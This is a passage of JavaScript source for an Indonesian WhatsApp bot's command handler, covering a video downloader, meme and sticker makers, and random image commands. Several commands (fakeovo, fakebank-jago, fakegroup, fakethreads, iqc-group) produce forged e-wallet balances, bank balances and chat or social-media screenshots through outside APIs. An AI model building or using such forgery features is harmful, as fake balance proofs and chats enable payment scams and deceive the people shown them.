          if (responApiX.data && responApiX.data.statusCode === 200 && responApiX.data.status) {
            const dataHasilX = responApiX.data.data
            let teksKeteranganX = `> 乂 *ᴛᴡɪᴛᴛᴇʀ*\n\n`
            teksKeteranganX += `╭─[ ✦ *ɪɴꜰᴏʀᴍᴀꜱɪ* ]\n`
            teksKeteranganX += `│ ⬡ ᴀᴜᴛʜᴏʀ : \`${dataHasilX.videoTitle}\`\n`
            teksKeteranganX += `╰─⬣\n\n`
            if (dataHasilX.videoDescription) {
              teksKeteranganX += `╭─[ ✦ *ᴅᴇꜱᴋʀɪᴘꜱɪ* ]\n│ ${dataHasilX.videoDescription.split('\n').join('\n│ ')}\n╰─⬣\n\n`
            }
            teksKeteranganX += `> ⬡ ᴍᴇᴅɪᴀ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴅᴏᴡɴʟᴏᴀᴅ ᴅᴀɴ ᴅɪᴋɪʀɪᴍ ꜱᴇᴄᴀʀᴀ ʟᴀɴɢꜱᴜɴɢ.`
            const tautanUnduhVideoX = dataHasilX.downloadLink
            const responBufferMediaX = await axios.get(tautanUnduhVideoX, { responseType: 'arraybuffer' })
            const bufferMediaXSiapKirim = Buffer.from(responBufferMediaX.data, 'binary')
            await sock.sendMessage(jid, {
              video: bufferMediaXSiapKirim,
              caption: teksKeteranganX.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: msg })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorUnduhX) {
          console.error(errorUnduhX)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ FAKEGROUP ] -----------------------\\

      case 'fakegroup': {
        const { url: avatarUrlFG, fromUpload: fgFromUpload } = await getImageUrlFromMsg(msg, text)
        let numberFG = '', titleFG = '', timeFG = ''
        if (fgFromUpload) {
          const parts = text.split('|').map(s => s.trim())
          numberFG = parts[0] || '1'
          titleFG = parts[1] || 'Group'
          timeFG = parts[2] || '12.00'
        } else {
          const parts = text.split('|').map(s => s.trim())
          numberFG = parts[0]
          titleFG = parts[1]
          timeFG = parts[2]
        }
        if (!numberFG || !titleFG || !timeFG || !avatarUrlFG) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴋɪʀɪᴍ/ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ : `.ꜰᴀᴋᴇɢʀᴏᴜᴘ 13 | ɴᴀᴍᴀ ɢʀᴜᴘ | 13.00`\n> ⬡ ᴅᴇɴɢᴀɴ ᴜʀʟ : `.ꜰᴀᴋᴇɢʀᴏᴜᴘ 13 | ɴᴀᴍᴀ ɢʀᴜᴘ | 13.00 | ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/maker/fakegroup?apikey=${cukiApiKey}&number=${encodeURIComponent(numberFG)}&title=${encodeURIComponent(titleFG)}&time=${encodeURIComponent(timeFG)}&avatarUrl=${encodeURIComponent(avatarUrlFG)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ꜰᴀᴋᴇ ɢʀᴏᴜᴘ — ᴍᴀᴋᴇʀ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ FAKEOVO ] -----------------------\\

      case 'fakeovo': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴏᴍɪɴᴀʟ ꜱᴀʟᴅᴏ ᴏᴠᴏ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ꜰᴀᴋᴇᴏᴠᴏ 2000000`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/maker/fakeovo?apikey=${cukiApiKey}&amount=${encodeURIComponent(text.trim())}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ꜰᴀᴋᴇ ᴏᴠᴏ\n> ɴᴏᴍɪɴᴀʟ : \`Rp ${text.trim()}\``, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ QC ] -----------------------\\

      case 'qc': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ᴜɴᴛᴜᴋ ᴅɪᴊᴀᴅɪᴋᴀɴ ꜱᴛɪᴋᴇʀ ǫᴄ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ǫᴄ ʜᴀʟᴏ`', msg)
        try {
          let ppWa = 'https://files.catbox.moe/1bsg0p.jpg'
          try {
            ppWa = await sock.profilePictureUrl(sender, 'image')
          } catch {}

          const { createCanvas, loadImage } = await import('canvas')
          const avatarImage = await loadImage(ppWa)

          const dummyCanvas = createCanvas(100, 100)
          const ctxDummy = dummyCanvas.getContext('2d')
          ctxDummy.font = '55px "Segoe UI", "Helvetica Neue", Helvetica, Arial, sans-serif'

          const wrapText = (context, text, maxWidth) => {
            const words = text.split(' ')
            const lines = []
            let line = ''
            for (let n = 0; n < words.length; n++) {
              let word = words[n]
              if (context.measureText(word).width > maxWidth) {
                let charLine = ''
                for (let i = 0; i < word.length; i++) {
                  let testCharLine = charLine + word[i]
                  if (context.measureText(testCharLine).width > maxWidth && i > 0) {
                    lines.push(charLine)
                    charLine = word[i]
                  } else {
                    charLine = testCharLine
                  }
                }
                word = charLine
              }
              const testLine = line + word + ' '
              const metrics = context.measureText(testLine)
              if (metrics.width > maxWidth && n > 0) {
                lines.push(line.trim())
                line = word + ' '
              } else {
                line = testLine
              }
            }
            if (line.trim()) lines.push(line.trim())
            return lines
          }

          const maxWidth = 550
          const textLines = wrapText(ctxDummy, text, maxWidth)

          const userName = pushname || 'User'
          ctxDummy.font = 'bold 40px "Segoe UI", "Helvetica Neue", Helvetica, Arial, sans-serif'
          const nameWidth = ctxDummy.measureText(userName).width

          ctxDummy.font = '55px "Segoe UI", "Helvetica Neue", Helvetica, Arial, sans-serif'
          const maxLineWidth = Math.max(...textLines.map(l => ctxDummy.measureText(l).width))

          const padding = 30
          const avatarSize = 130
          const gap = 30
          const bubbleX = padding + avatarSize + gap

          const innerPadX = 35
          const innerPadY = 35

          const bubbleWidth = Math.max(nameWidth, maxLineWidth) + (innerPadX * 2)

          const nameHeight = 40
          const gapNameText = 15
          const textLineHeight = 65
          const bubbleHeight = innerPadY + nameHeight + gapNameText + (textLines.length * textLineHeight) - 15 + innerPadY

          const contentWidth = bubbleX + bubbleWidth + padding
          const contentHeight = Math.max(avatarSize, bubbleHeight) + (padding * 2)

          const canvas = createCanvas(contentWidth, contentHeight)
          const ctx = canvas.getContext('2d')

          const isDark = Math.random() > 0.5
          const bgColor = isDark ? '#1f2c34' : '#ffffff'
          const nameColor = isDark ? '#53bdeb' : '#075e54'
          const textColor = isDark ? '#ffffff' : '#000000'

          const startY = padding

          ctx.fillStyle = bgColor
          const radius = 30
          ctx.beginPath()
          ctx.moveTo(bubbleX + radius, startY)
          ctx.lineTo(bubbleX + bubbleWidth - radius, startY)
          ctx.quadraticCurveTo(bubbleX + bubbleWidth, startY, bubbleX + bubbleWidth, startY + radius)
          ctx.lineTo(bubbleX + bubbleWidth, startY + bubbleHeight - radius)
          ctx.quadraticCurveTo(bubbleX + bubbleWidth, startY + bubbleHeight, bubbleX + bubbleWidth - radius, startY + bubbleHeight)
          ctx.lineTo(bubbleX + radius, startY + bubbleHeight)
          ctx.quadraticCurveTo(bubbleX, startY + bubbleHeight, bubbleX, startY + bubbleHeight - radius)
          ctx.lineTo(bubbleX, startY + radius)
          ctx.quadraticCurveTo(bubbleX, startY, bubbleX + radius, startY)
          ctx.closePath()
          ctx.fill()

          ctx.beginPath()
          ctx.moveTo(bubbleX, startY + 30)
          ctx.lineTo(bubbleX - 25, startY + 30)
          ctx.lineTo(bubbleX, startY + 55)
          ctx.closePath()
          ctx.fill()

          ctx.save()
          ctx.beginPath()
          ctx.arc(padding + avatarSize / 2, startY + avatarSize / 2, avatarSize / 2, 0, Math.PI * 2, true)
          ctx.closePath()
          ctx.clip()

          const imgRatio = avatarImage.width / avatarImage.height
          let drawWidth = avatarSize
          let drawHeight = avatarSize
          let drawX = padding
          let drawY = startY
          if (imgRatio > 1) {
            drawWidth = avatarSize * imgRatio
            drawX = padding - (drawWidth - avatarSize) / 2
          } else if (imgRatio < 1) {
            drawHeight = avatarSize / imgRatio
            drawY = startY - (drawHeight - avatarSize) / 2
          }
          ctx.drawImage(avatarImage, drawX, drawY, drawWidth, drawHeight)

          ctx.restore()

          const nameY = startY + innerPadY + nameHeight
          ctx.font = 'bold 40px "Segoe UI", "Helvetica Neue", Helvetica, Arial, sans-serif'
          ctx.fillStyle = nameColor
          ctx.fillText(userName, bubbleX + innerPadX, nameY - 5)

          ctx.font = '55px "Segoe UI", "Helvetica Neue", Helvetica, Arial, sans-serif'
          ctx.fillStyle = textColor
          let textY = nameY + gapNameText + 45
          for (const line of textLines) {
            ctx.fillText(line, bubbleX + innerPadX, textY)
            textY += textLineHeight
          }

          const rawBuffer = canvas.toBuffer('image/png')

          const sharpModule = await import('sharp')
          const sharp = sharpModule.default || sharpModule
          const stickerRawBuf = await sharp(rawBuffer)
            .resize(512, 512, {
              fit: 'contain',
              background: { r: 0, g: 0, b: 0, alpha: 0 }
            })
            .webp({ quality: 90, lossless: false })
            .toBuffer()

          const stickerBuffer = addExifToSticker(stickerRawBuf)

          await sock.sendMessage(jid, {
            sticker: stickerBuffer,
            contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                    newsletterJid: config.channelId,
                    newsletterName: config.channelName,
                    serverMessageId: 143
                }
            }
          }, { quoted: msg })

        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ NULIS ] -----------------------\\

      case 'nulis': {
        if (!text) return reply(sock, jid, `> ⬣ *ɴᴜʟɪꜱ — ʜᴀɴᴅᴡʀɪᴛɪɴɢ*\n> ⬡ ꜰᴏʀᴍᴀᴛ: \`${prefix}nulis teks kamu\``, msg)
        await reactLoading()
        try {
          const _apiNulis = `https://api.nexray.eu.cc/maker/nulis?text=${encodeURIComponent(text)}`
          await sendImage(sock, jid, _apiNulis, `> 乂 *ɴᴜʟɪꜱ — ʜᴀɴᴅᴡʀɪᴛɪɴɢ*\n> _ɪɴɪ ᴋᴀᴋᴀᴋ ᴛᴜʟɪꜱᴀɴʏᴀᴀᴀ_ ✍️`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ᴇʀʀᴏʀ: \`${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\``, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ FAKESTORY ] -----------------------\\

      case 'fakestory': {
        const { url: _avatarFS, fromUpload: _fuFS } = await getImageUrlFromMsg(msg, null)
        const _partsFS = text ? text.split('|').map(s => s.trim()) : []
        const _captionFS = _partsFS[0] || 'halo'
        const _usernameFS = _partsFS[1] || pushname || sender.split('@')[0]
        let _avatarUrlFS = _avatarFS
        if (!_avatarUrlFS) {
          try { _avatarUrlFS = await sock.profilePictureUrl(sender, 'image') } catch { _avatarUrlFS = 'https://i.pravatar.cc/200' }
        }
        try {
          const _apiFS = `https://api.nexray.eu.cc/maker/fakestory?username=${encodeURIComponent(_usernameFS)}&caption=${encodeURIComponent(_captionFS)}&avatar=${encodeURIComponent(_avatarUrlFS)}`
          await sendImage(sock, jid, _apiFS, `> 乂 *ꜰᴀᴋᴇ ꜱᴛᴏʀʏ*\n> _${_captionFS}_ 📸`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ᴇʀʀᴏʀ: \`${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\``, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ FAKELOBYFF ] -----------------------\\

      case 'fakelobyff': {
        if (!text) return reply(sock, jid, `> ⬣ *ꜰᴀᴋᴇ ʟᴏʙʏ ꜰꜰ*\n> ⬡ ꜰᴏʀᴍᴀᴛ: \`${prefix}fakelobyff nickname\``, msg)
        await reactLoading()
        try {
          const _apiFF = `https://api.nexray.eu.cc/maker/fakelobyff?nickname=${encodeURIComponent(text.trim())}`
          await sendImage(sock, jid, _apiFF, `> 乂 *ꜰᴀᴋᴇ ʟᴏʙʏ ꜰꜰ*\n> ⬡ ɴɪᴄᴋ: \`${text.trim()}\``, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ᴇʀʀᴏʀ: \`${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\``, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ FAKELOBYML ] -----------------------\\

      case 'fakelobyml': {
        const { url: _avatarML } = await getImageUrlFromMsg(msg, null)
        const _partsML = text ? text.split('|').map(s => s.trim()) : []
        const _nickML = _partsML[0] || pushname || 'Player'
        let _avatarUrlML = _avatarML
        if (!_avatarUrlML) {
          try { _avatarUrlML = await sock.profilePictureUrl(sender, 'image') } catch { _avatarUrlML = 'https://i.pravatar.cc/200' }
        }
        try {
          const _apiML = `https://api.nexray.eu.cc/maker/fakelobyml?avatar=${encodeURIComponent(_avatarUrlML)}&nickname=${encodeURIComponent(_nickML)}`
          await sendImage(sock, jid, _apiML, `> 乂 *ꜰᴀᴋᴇ ʟᴏʙʏ ᴍʟ*\n> ⬡ ɴɪᴄᴋ: \`${_nickML}\``, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ᴇʀʀᴏʀ: \`${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\``, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ FAKEBANK-JAGO / FAKEJAGO ] -----------------------\\

      case 'fakebank-jago':
      case 'fakejago': {
        const _partsJago = text ? text.split('|').map(s => s.trim()) : []
        const _namaJago = _partsJago[0] || pushname || 'User'
        const _saldoJago = _partsJago[1] || '1000000'
        try {
          const _apiJago = `https://api.nexray.eu.cc/maker/fakebank-jago?nama=${encodeURIComponent(_namaJago)}&saldo=${encodeURIComponent(_saldoJago)}`
          await sendImage(sock, jid, _apiJago, `> 乂 *ꜰᴀᴋᴇ ʙᴀɴᴋ ᴊᴀɢᴏ*\n> ⬡ ɴᴀᴍᴀ: \`${_namaJago}\`\n> ⬡ ꜱᴀʟᴅᴏ: \`Rp ${parseInt(_saldoJago).toLocaleString('id-ID')}\``, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ᴇʀʀᴏʀ: \`${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\``, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ FAKETHREADS ] -----------------------\\

      case 'fakethreads': {
        const { url: _avatarFT } = await getImageUrlFromMsg(msg, null)
        const _partsFT = text ? text.split('|').map(s => s.trim()) : []
        const _textFT = _partsFT[0] || 'hello world'
        const _userFT = _partsFT[1] || pushname || sender.split('@')[0]
        const _likesFT = _partsFT[2] || String(Math.floor(Math.random() * 9999) + 1)
        let _avatarUrlFT = _avatarFT
        if (!_avatarUrlFT) {
          try { _avatarUrlFT = await sock.profilePictureUrl(sender, 'image') } catch { _avatarUrlFT = 'https://i.pravatar.cc/200' }
        }
        try {
          const _apiFT = `https://api.nexray.eu.cc/maker/fakethreads?username=${encodeURIComponent(_userFT)}&avatar=${encodeURIComponent(_avatarUrlFT)}&text=${encodeURIComponent(_textFT)}&likes=${encodeURIComponent(_likesFT)}`
          await sendImage(sock, jid, _apiFT, `> 乂 *ꜰᴀᴋᴇ ᴛʜʀᴇᴀᴅꜱ*\n> _${_textFT}_ 🧵`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ᴇʀʀᴏʀ: \`${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\``, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ PAP ] -----------------------\\

      case 'pap': {
        await reactLoading()
        try {
          const _apiPap = `https://api.nexray.eu.cc/random/pap`
          await sendImage(sock, jid, _apiPap, `> 乂 *ᴘᴀᴘ — ʀᴀɴᴅᴏᴍ*\n> ⬡ ꜱᴇᴍᴏɢᴀ ꜱᴜᴋᴀ 😍`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ᴇʀʀᴏʀ: \`${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\``, msg)
        }
        await reactDone()
        break
      }

      //---------------------[ CECANVIETNAM / CECAN-VIETNAM ] -----------------------\\

      case 'cecanvietnam':
      case 'cecan-vietnam': { await reactLoading(); try { await sendImage(sock, jid, 'https://api.nexray.eu.cc/random/cecan/vietnam', `> 乂 *ᴄᴇᴄᴀɴ — ᴠɪᴇᴛɴᴀᴍ* 🇻🇳`, msg) } catch (err) { await reply(sock, jid, `> ❌ \`${err?.message}\``, msg) } await reactDone(); break }

      //---------------------[ CECANTHAILAND / CECAN-THAILAND ] -----------------------\\

      case 'cecanthailand':
      case 'cecan-thailand': { await reactLoading(); try { await sendImage(sock, jid, 'https://api.nexray.eu.cc/random/cecan/thailand', `> 乂 *ᴄᴇᴄᴀɴ — ᴛʜᴀɪʟᴀɴᴅ* 🇹🇭`, msg) } catch (err) { await reply(sock, jid, `> ❌ \`${err?.message}\``, msg) } await reactDone(); break }

      //---------------------[ CECANKOREA / CECAN-KOREA ] -----------------------\\

      case 'cecankorea':
      case 'cecan-korea': { await reactLoading(); try { await sendImage(sock, jid, 'https://api.nexray.eu.cc/random/cecan/korea', `> 乂 *ᴄᴇᴄᴀɴ — ᴋᴏʀᴇᴀ* 🇰🇷`, msg) } catch (err) { await reply(sock, jid, `> ❌ \`${err?.message}\``, msg) } await reactDone(); break }

      //---------------------[ CECANJAPAN / CECAN-JAPAN ] -----------------------\\

      case 'cecanjapan':
      case 'cecan-japan': { await reactLoading(); try { await sendImage(sock, jid, 'https://api.nexray.eu.cc/random/cecan/japan', `> 乂 *ᴄᴇᴄᴀɴ — ᴊᴀᴘᴀɴ* 🇯🇵`, msg) } catch (err) { await reply(sock, jid, `> ❌ \`${err?.message}\``, msg) } await reactDone(); break }

      //---------------------[ CECANINDONESIA / CECAN-INDONESIA ] -----------------------\\

      case 'cecanindonesia':
      case 'cecan-indonesia': { await reactLoading(); try { await sendImage(sock, jid, 'https://api.nexray.eu.cc/random/cecan/indonesia', `> 乂 *ᴄᴇᴄᴀɴ — ɪɴᴅᴏɴᴇꜱɪᴀ* 🇮🇩`, msg) } catch (err) { await reply(sock, jid, `> ❌ \`${err?.message}\``, msg) } await reactDone(); break }

      //---------------------[ CECANCHINA / CECAN-CHINA ] -----------------------\\

      case 'cecanchina':
      case 'cecan-china': { await reactLoading(); try { await sendImage(sock, jid, 'https://api.nexray.eu.cc/random/cecan/china', `> 乂 *ᴄᴇᴄᴀɴ — ᴄʜɪɴᴀ* 🇨🇳`, msg) } catch (err) { await reply(sock, jid, `> ❌ \`${err?.message}\``, msg) } await reactDone(); break }

      //---------------------[ BA ] -----------------------\\

      case 'ba': { await reactLoading(); try { await sendImage(sock, jid, 'https://api.nexray.eu.cc/random/ba', `> 乂 *ʙᴀ — ʀᴀɴᴅᴏᴍ* 🔥`, msg) } catch (err) { await reply(sock, jid, `> ❌ \`${err?.message}\``, msg) } await reactDone(); break }

      //---------------------[ BLURFACE ] -----------------------\\

      case 'blurface': {
        const { url: _urlBF } = await getImageUrlFromMsg(msg, text)
        if (!_urlBF) return reply(sock, jid, `> ⬣ *ʙʟᴜʀꜰᴀᴄᴇ*\n> ⬡ ʀᴇᴘʟʏ/ᴋɪʀɪᴍ ꜰᴏᴛᴏ ᴀᴛᴀᴜ ᴜʀʟ: \`${prefix}blurface https://link.jpg\``, msg)
        await reactLoading()
        try {
          const _apiBF = `https://api.nexray.eu.cc/tools/blurface?url=${encodeURIComponent(_urlBF)}`
          await sendImage(sock, jid, _apiBF, `> 乂 *ʙʟᴜʀꜰᴀᴄᴇ*\n> ⬡ ᴍᴜᴋᴀ ʙᴇʀʜᴀꜱɪʟ ᴅɪʙʟᴜʀ 😎`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          await reply(sock, jid, `> ❌ ᴇʀʀᴏʀ: \`${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\``, msg)
        }
        await reactDone()
        break
      }

            //---------------------[ IQCGROUP / IQC-GROUP ] -----------------------\\

            case 'iqcgroup':
      case 'iqc-group': {
        const quotedMsgIQCGroup = msg.message?.extendedTextMessage?.contextInfo?.quotedMessage
        const quotedTextIQCGroup = quotedMsgIQCGroup ? (quotedMsgIQCGroup.conversation || quotedMsgIQCGroup.extendedTextMessage?.text || '') : ''
        const inputIQCGroup = text || quotedTextIQCGroup
        if (!inputIQCGroup) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴊᴀᴅɪᴋᴀɴ ɢᴀᴍʙᴀʀ ᴄʜᴀᴛ ɪǫᴄ ɢʀᴏᴜᴘ.\n> ⬡ ᴄᴏɴᴛᴏʜ ᴀᴄᴀᴋ : `.ɪQᴄɢʀᴏᴜᴘ ʜᴀɪ ʙᴀɴɢ ᴀᴋᴜ ᴅɪᴀᴊᴀᴋ ɢᴀᴋ`\n> ⬡ ᴀᴛᴀᴜ ᴍᴀɴᴜᴀʟ : `.ɪQᴄɢʀᴏᴜᴘ ʜᴀɪ ʙᴀɴɢ | ɴᴀᴍᴀ ᴜꜱᴇʀ | 100 | 12.00`', msg)
        const partsIQCGroup = inputIQCGroup.split('|').map(s => s.trim())
        const textIQCGroup = partsIQCGroup[0]
        let nameIQCGroup = partsIQCGroup[1]
        let batteryIQCGroup = partsIQCGroup[2]
        let timeIQCGroup = partsIQCGroup[3]
        if (!nameIQCGroup) nameIQCGroup = pushname || 'User'
        if (!batteryIQCGroup || !timeIQCGroup) {
          batteryIQCGroup = Math.floor(Math.random() * 100) + 1
          timeIQCGroup = `${String(Math.floor(Math.random() * 24)).padStart(2, '0')}.${String(Math.floor(Math.random() * 60)).padStart(2, '0')}`
        }
        try {
          const apiUrlIQCGroup = `https://api.cuki.biz.id/api/maker/iqc-group?apikey=${cukiApiKey}&text=${encodeURIComponent(textIQCGroup)}&name=${encodeURIComponent(nameIQCGroup)}&battery=${encodeURIComponent(batteryIQCGroup)}&time=${encodeURIComponent(timeIQCGroup)}`
          await sendImage(sock, jid, apiUrlIQCGroup, `> 乂 *ɪǫᴄ ɢʀᴏᴜᴘ\n> ɴᴀᴍᴀ : \`${nameIQCGroup}\`\n> ʙᴀᴛᴇʀᴀɪ : \`${batteryIQCGroup}%\`\n> ᴡᴀᴋᴛᴜ : \`${timeIQCGroup}\``, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

            //---------------------[ DOGECHEEMS ] -----------------------\\

            case 'dogecheems': {
        const partsDoge = text.split('|').map(s => s.trim())
        if (partsDoge.length < 2) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ ᴀᴛᴀᴜ ᴋᴜʀᴀɴɢ ʟᴇɴɢᴋᴀᴘ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴅᴏɢᴇᴄʜᴇᴇᴍꜱ ᴛᴇᴋꜱ ꜱᴀᴛᴜ | ᴛᴇᴋꜱ ᴅᴜᴀ`', msg)
        try {
          const apiUrlDoge = `https://api.cuki.biz.id/api/canvas/meme/dogecheems?apikey=${cukiApiKey}&text1=${encodeURIComponent(partsDoge[0])}&text2=${encodeURIComponent(partsDoge[1])}`
          await sendImage(sock, jid, apiUrlDoge, `> 乂 *ᴅᴏɢᴇ ᴄʜᴇᴇᴍꜱ — ᴍᴇᴍᴇ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ JARVIS ] -----------------------\\

      case 'jarvis': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ᴛᴇᴋꜱ ᴜɴᴛᴜᴋ ᴍᴇᴍᴇ ᴊᴀʀᴠɪꜱ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴊᴀʀᴠɪꜱ ᴊᴀʀᴠɪꜱ ᴛᴏʟᴏɴɢ ᴀɴᴜᴋᴀɴ ɪᴛᴜ`', msg)
        try {
          const apiUrlJarvis = `https://api.cuki.biz.id/api/canvas/meme/jarvis?apikey=${cukiApiKey}&text=${encodeURIComponent(text.trim())}`
          await sendImage(sock, jid, apiUrlJarvis, `> 乂 *ᴊᴀʀᴠɪꜱ — ᴍᴇᴍᴇ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ MAJULU ] -----------------------\\

      case 'majulu': {
        const partsMaju = text.split('|').map(s => s.trim())
